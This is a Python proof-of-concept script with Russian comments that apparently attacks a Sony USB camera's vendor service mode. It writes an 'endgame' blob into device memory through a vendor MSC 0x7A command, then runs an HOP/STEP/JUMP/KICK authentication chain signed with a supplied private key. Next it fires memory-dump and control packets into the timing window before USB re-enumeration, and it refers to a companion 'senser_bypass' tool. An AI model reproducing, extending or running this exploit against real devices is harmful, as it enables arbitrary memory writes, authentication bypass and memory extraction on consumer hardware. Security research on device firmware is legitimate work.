#!/usr/bin/env python3
"""
poc_window_probe.py — Plan A: pFunc probes in the KICK->promotion window.

Flow:
  1. (optional) 4124 B endgame blob write @0x0C00AB80 via MSC 0x7A
  2. StartSenser -> wait GONE -> settle MSC 0x0F4F
  3. HOP -> STEP -> JUMP -> KICK on the SAME MSC handle
  4. IMMEDIATELY after KICK r=6 data0=1: probe pFuncs in the window
     BEFORE the USB stack re-enumerates to 0x336

Rust-port semantics (senser_bypass.rs):
  - salt-aware auth ret: ret = ((~cmd) & 0xFFFF) - salt
  - no drain between candidates (one drain before first only)
  - single read budget across both IN EPs per candidate
  - break on first response
  - --one-shot: only product s4 v0, no drain (window measurement)

Windows: libusb-1.0.dll must be loadable. We point PyUSB at an explicit
path (default: next to python.exe) via usb.backend.libusb1.get_backend.

Usage:
  python poc_window_probe.py --key analysis\\keys\\our_senser_private.pem
  python poc_window_probe.py --key ... --blob blob_4124.bin --blob-va 0x0C00AB80
  python poc_window_probe.py --key ... --one-shot
"""

import argparse, hashlib, os, struct, sys, time
import usb.core
import usb.util
import usb.backend.libusb1
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding

MSC_PID    = 0x0F4F
SENSER_PID = 0x0336
SETTLE_MAX_S = 30.0

# ---------------------------------------------------------------- libusb backend
# Явный путь к libusb-1.0.dll. По умолчанию — рядом с python.exe.
# При необходимости переопределите переменной окружения LIBUSB1_DLL.
def _load_backend():
    candidates = []
    env = os.environ.get("LIBUSB1_DLL")
    if env:
        candidates.append(env)
    # рядом с python.exe
    candidates.append(os.path.join(os.path.dirname(sys.executable), "libusb-1.0.dll"))
    # текущий каталог
    candidates.append(os.path.join(os.getcwd(), "libusb-1.0.dll"))
    for p in candidates:
        if p and os.path.isfile(p):
            be = usb.backend.libusb1.get_backend(find_library=lambda _: p)
            if be is not None:
                print(f"[usb] backend ok: {p}")
                return be
    # fallback: авто-поиск
    be = usb.backend.libusb1.get_backend()
    if be is not None:
        print("[usb] backend ok: auto")
    else:
        print("[usb] WARNING: libusb backend is None")
    return be

_BACKEND = _load_backend()

def usb_find(**kw):
    return usb.core.find(backend=_BACKEND, **kw)

# ---------------------------------------------------------------- SenserPacket
# Header LE 12 bytes: size u32, pFunc u16, seq u16, version u8, micon u8,
#                     offsetType u8, response u8

def sph(size, pfunc, seq, version=0, micon=0, offset_type=0, response=0):
    return struct.pack('<IHHBBBB', size, pfunc, seq,
                       version, micon, offset_type, response)

def pkt_memdump(base, size, seq, version=0):
    """Clean path: size==16, payload={base u32, size u32, pad u64}."""
    return (sph(16, 0xFF03, seq, version=version)
            + struct.pack('<II', base, size) + b'\x00' * 8)

def pkt_productinfo(seq, version=0):
    """Clean path: size==4, payload={cat u16, cmd u16}=0,0."""
    return sph(4, 0x10, seq, version=version) + struct.pack('<HH', 0, 0)

def pkt_adjctl(cat, cmd, seq, version=0):
    """Clean path: size==4, payload={cat u16, cmd u16}."""
    return sph(4, 0x40, seq, version=version) + struct.pack('<HH', cat, cmd)

# ---------------------------------------------------------------- AuthPacket
# BE 516 B: cmd i16 = ~c, salt u16 = 0, data[512]

def auth_pkt(cmd, data=b''):
    return struct.pack('>hH', ~cmd, 0) + bytes(data[:512]).ljust(512, b'\x00')

def decode_auth_ret(resp):
    if len(resp) < 4:
        return None, b''
    cmd_raw = struct.unpack('>h', resp[:2])[0]
    salt = struct.unpack('>H', resp[2:4])[0]
    return ((~cmd_raw) & 0xFFFF) - salt, resp[4:516]

# ---------------------------------------------------------------- USB helpers

def find_stable(dev_pids, settle=2.0, max_wait=SETTLE_MAX_S, quiet=False):
    """Wait for a PID stable for `settle` sec, tolerating GONE/transient PIDs."""
    t0 = time.time()
    last_pid, last_change = None, t0
    while time.time() - t0 < max_wait:
        dev = None
        for pid in dev_pids:
            dev = usb_find(idVendor=0x054C, idProduct=pid)
            if dev is not None:
                break
        if dev is None:
            last_pid = None
            time.sleep(0.3)
            continue
        cur = dev.idProduct
        if cur != last_pid:
            last_pid, last_change = cur, time.time()
            if not quiet:
                print(f"[find] PID=0x{cur:04x} @+{time.time()-t0:.1f}s")
        elif time.time() - last_change >= settle:
            if not quiet:
                print(f"[find] settled PID=0x{cur:04x}")
            return dev
        time.sleep(0.3)
    return None

def claim(dev):
    try:
        if dev.is_kernel_driver_active(0):
            dev.detach_kernel_driver(0)
    except Exception:
        pass
    try:
        usb.util.claim_interface(dev, 0)
    except usb.core.USBError:
        usb.util.dispose_resources(dev)
        usb.util.claim_interface(dev, 0)

def get_eps(dev):
    cfg = dev.get_active_configuration()
    intf = cfg[(0, 0)]
    ep_out, ep_ins = None, []
    for ep in intf:
        a = ep.bEndpointAddress
        if (a & 0x80) == 0 and ep_out is None:
            ep_out = ep
        elif (a & 0x80) != 0:
            ep_ins.append(ep)
    ep_ins.sort(key=lambda e: e.bEndpointAddress)
    return ep_out, ep_ins

def drain(ep, tmo_ms=10, max_reads=4):
    n = 0
    while n < max_reads:
        try:
            d = bytes(ep.read(512, tmo_ms))
            if not d:
                break
            n += 1
        except usb.core.USBTimeoutError:
            break
        except Exception:
            break

# ---------------------------------------------------------------- MSC 0x7A
# CBW 31 B: signature 'USBC', tag, dlen, flags, lun, cblen, cdb16
# CDB 8 B:  0x7A, dst, 6 zeros
# blob:     dsize u32 = 16+len, cmd u16=0x04F0, dir u16=1, rsv u64,
#           addr u64 LE, len u64 LE, body

def msc_write_0x7a(ep_out, ep_in, addr, body, tag=1):
    blob  = struct.pack('<IHH', 16 + len(body), 0x04F0, 0x0001)
    blob += b'\x00' * 8
    blob += struct.pack('<QQ', addr, len(body))
    blob += body

    cdb = bytes([0x7A, 0x01]) + b'\x00' * 6
    # flags 0x80 = OUT/write (bit7=1). 0x00 was read — wrong for WRITE.
    cbw = (struct.pack('<IIIBBB', 0x43425355, tag, len(blob), 0x80, 0, 8)
           + cdb + b'\x00' * 8)                       # 31 B total

    ep_out.write(cbw,  2000)
    ep_out.write(blob, 4000)

    try:
        csw = bytes(ep_in.read(13, 5000))
    except usb.core.USBTimeoutError:
        # CSW timeout: body likely already landed (see hopfix notes)
        return {'tag': tag, 'residue': None, 'status': None, 'csw_timeout': True}

    if len(csw) != 13:
        return None
    sig, ctag, residue, status = struct.unpack('<IIIB', csw)
    if sig != 0x53425355:
        return None
    return {'tag': ctag, 'residue': residue, 'status': status}

# ---------------------------------------------------------------- StartSenser

def start_senser(dev):
    """Vendor 0x43, wValue=0x37FF, wIndex=0xD7AA. May raise (expected)."""
    try:
        dev.ctrl_transfer(0x40, 0x43, 0x37FF, 0xD7AA, None, 2000)
    except usb.core.USBError as e:
        print(f"[StartSenser] {e} (expected)")

# ---------------------------------------------------------------- window probe

def probe_window(ep_out, ep_ins, t_ref, tmo_read=25, one_shot=False, log=print):
    """
    Called IMMEDIATELY after KICK r=6 data0=1 on the SAME handle.
    Rust-port semantics: no drain between candidates, one read budget per
    candidate across both IN EPs, salt-aware ret (done in decode_auth_ret).
    """
    candidates = [
        ("product s4 v0",   pkt_productinfo(seq=1, version=0)),
        ("memdump s16 v0",  pkt_memdump(0x0C017EB0, 0x20, seq=1, version=0)),
        ("adjctl  s4 v0",   pkt_adjctl(0x0603, 1, seq=2, version=0)),
        ("product s4 v1",   pkt_productinfo(seq=3, version=1)),   # flag-in-version
        ("memdump s16 v1",  pkt_memdump(0x0C017EB0, 0x20, seq=3, version=1)),
        ("adjctl  s4 v1",   pkt_adjctl(0x0603, 1, seq=4, version=1)),
    ]
    if one_shot:
        candidates = candidates[:1]

    hits, alive = [], True
    # one drain before the first candidate only (clear stale replies)
    if not one_shot:
        for ep in ep_ins:
            drain(ep, tmo_ms=10, max_reads=4)

    for name, pkt in candidates:
        if not alive:
            break

        # 1) OUT — failure here means promotion already started
        try:
            ep_out.write(pkt, 150)
            dt_w = time.time() - t_ref
        except usb.core.USBTimeoutError:
            log(f"[window] {name}: OUT tmo @+{time.time()-t_ref:.3f}s -> closed")
            alive = False
            break
        except Exception as e:
            log(f"[window] {name}: OUT err {e} @+{time.time()-t_ref:.3f}s -> closed")
            alive = False
            break

        # 2) IN — single shared budget across both EPs (Rust read_raw_timeout)
        got = False
        deadline = time.time() + tmo_read / 1000.0
        for ep in ep_ins:
            remaining_ms = max(1, int((deadline - time.time()) * 1000))
            if remaining_ms <= 1 and got:
                break
            try:
                d = bytes(ep.read(512, remaining_ms))
                if d:
                    dt_r = time.time() - t_ref
                    log(f"[window] *** RESP 0x{ep.bEndpointAddress:02x} <- {name} "
                        f"@+{dt_r:.3f}s len={len(d)}: {d.hex()[:120]}")
                    hits.append({
                        'name': name, 'ep': ep.bEndpointAddress,
                        'data': d, 'dt': dt_r,
                    })
                    got = True
                    break
            except usb.core.USBTimeoutError:
                pass
            except Exception as e:
                log(f"[window] {name} IN 0x{ep.bEndpointAddress:02x}: {e}")
                alive = False
                break

        if not got and alive:
            log(f"[window] {name}: NO resp (w @+{dt_w:.3f}s, r @+{time.time()-t_ref:.3f}s)")
    return hits

# ---------------------------------------------------------------- auth chain

def do_auth_chain(ep_out, ep_in, key_path):
    priv = serialization.load_pem_private_key(
        open(key_path, 'rb').read(), password=None)

    # HOP
    ep_out.write(auth_pkt(1, b'C'), 2000)
    resp = bytes(ep_in.read(516, 2000))
    ret, data = decode_auth_ret(resp)
    print(f"[auth] HOP ret={ret} data[:20]={data[:20].hex()}")
    if ret != 9:
        return False, None, f"HOP ret={ret}"
    key_id    = struct.unpack('<I', data[0x11:0x15])[0]
    cam_nonce = data[0x15:0x35]
    print(f"[auth] keyId={key_id} camNonce={cam_nonce.hex()}")

    # STEP
    host_nonce = hashlib.sha256(
        b'poc' + time.time_ns().to_bytes(8, 'little')).digest()
    step_data = struct.pack('<HI', 0x0006, 512) + host_nonce
    ep_out.write(auth_pkt(0x0A, step_data), 2000)
    resp = bytes(ep_in.read(516, 2000))
    ret, _ = decode_auth_ret(resp)
    print(f"[auth] STEP ret={ret} (expect 11)")
    if ret != 0x0B:
        return False, None, f"STEP ret={ret}"

    # JUMP
    sig = priv.sign(host_nonce + cam_nonce,
                    padding.PKCS1v15(), hashes.SHA256())
    assert len(sig) == 512, f"sig len={len(sig)} != 512"
    ep_out.write(auth_pkt(0x0C, sig), 2000)
    resp = bytes(ep_in.read(516, 2000))
    ret, _ = decode_auth_ret(resp)
    print(f"[auth] JUMP ret={ret} (expect 4)")
    if ret != 4:
        return False, None, f"JUMP ret={ret}"

    # KICK — timestamp AFTER the read returns: that is the instant we KNOW
    # the gadget accepted the KICK. The window opens now.
    ep_out.write(auth_pkt(7, b'\xff' + b'\x00' * 0x1FF), 2000)
    resp = bytes(ep_in.read(516, 2000))
    t_kick = time.time()
    ret, data = decode_auth_ret(resp)
    print(f"[auth] KICK ret={ret} data[:8]={data[:8].hex()}")
    if ret != 6 or data[0] != 1:
        return False, t_kick, f"KICK ret={ret} data0={data[0] if data else None}"
    return True, t_kick, {'cam_nonce': cam_nonce, 'host_nonce': host_nonce,
                          'key_id': key_id,
                          'hop_ret': 9, 'step_ret': 0x0B,
                          'jump_ret': 4, 'kick_ret': 6}

# ---------------------------------------------------------------- main

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--key', required=True, help='RSA-4096 private key PEM')
    ap.add_argument('--blob', help='optional 4124 B endgame blob to write first')
    ap.add_argument('--blob-va', type=lambda x: int(x, 0), default=0x0C00AB80)
    ap.add_argument('--skip-start', action='store_true')
    ap.add_argument('--skip-wait',  action='store_true')
    ap.add_argument('--tmo-read', type=int, default=25,
                    help='IN read timeout per candidate, ms (default 25)')
    ap.add_argument('--one-shot', action='store_true',
                    help='only product s4 v0, no drain — window measurement')
    args = ap.parse_args()

    print("=" * 70)
    print("Plan A: pFunc probe in KICK->promotion window")
    print("=" * 70)

    if _BACKEND is None:
        print("libusb backend is None — check libusb-1.0.dll")
        return 10

    dev = find_stable((MSC_PID, SENSER_PID), settle=2.0)
    if dev is None:
        print("no camera")
        return 1
    print(f"device PID=0x{dev.idProduct:04x}")

    claim(dev)
    ep_out, ep_ins = get_eps(dev)
    if not ep_ins:
        print("no IN endpoints")
        return 5
    print(f"EP_OUT=0x{ep_out.bEndpointAddress:02x} "
          f"EP_INs={[hex(e.bEndpointAddress) for e in ep_ins]}")

    # optional blob write (must happen before StartSenser, on fresh door)
    if args.blob:
        body = open(args.blob, 'rb').read()
        print(f"blob write: {len(body)}B @0x{args.blob_va:08x}")
        try:
            r = msc_write_0x7a(ep_out, ep_ins[0], args.blob_va, body)
        except Exception as e:
            print(f"blob write exception: {e}")
            return 2
        print(f"CSW: {r}")
        if r is None:
            print("blob write failed (no CSW)")
            return 2
        if r.get('csw_timeout'):
            print("CSW timeout — assuming body landed, continuing")
        elif r['status'] != 0:
            print("blob write failed (door wedged?)")
            return 2

    # StartSenser + cycle wait
    if not args.skip_start:
        print("StartSenser ...")
        start_senser(dev)
        try:
            usb.util.dispose_resources(dev)
        except Exception:
            pass
        if not args.skip_wait:
            print("waiting for GONE ...")
            t0, gone = time.time(), False
            while time.time() - t0 < 20.0:
                if usb_find(idVendor=0x054C, idProduct=MSC_PID) is None:
                    gone = True
                    print(f"GONE @+{time.time()-t0:.1f}s")
                    break
                time.sleep(0.3)
            if not gone:
                print("no GONE (service may already be up)")
        dev = find_stable((MSC_PID,), settle=2.0)
        if dev is None:
            print("no camera after cycle")
            return 3
        print(f"settled PID=0x{dev.idProduct:04x}")
        claim(dev)
        ep_out, ep_ins = get_eps(dev)
        print(f"EP_OUT=0x{ep_out.bEndpointAddress:02x} "
              f"EP_INs={[hex(e.bEndpointAddress) for e in ep_ins]}")

    # auth chain
    print("auth chain ...")
    ok, t_kick, info = do_auth_chain(ep_out, ep_ins[0], args.key)
    if not ok:
        print(f"AUTH FAILED: {info}")
        return 4
    print(f"AUTH OK t_kick={t_kick:.3f}")

    # PROBE WINDOW — SAME handle, NO find/reset/claim, NO sleep
    print("probing window (same handle) ...")
    hits = probe_window(ep_out, ep_ins, t_kick,
                        tmo_read=args.tmo_read, one_shot=args.one_shot)

    if hits:
        print(f"=== {len(hits)} HITS ===")
        for h in hits:
            print(f"  {h['name']} @0x{h['ep']:02x} @+{h['dt']:.3f}s: "
                  f"{h['data'].hex()[:200]}")
    else:
        print("no hits in window")

    report = {
        'auth': info if ok else None,
        'hits': hits,
    }
    print(f"[report] {report}")

    print("done")
    return 0

if __name__ == '__main__':
    sys.exit(main())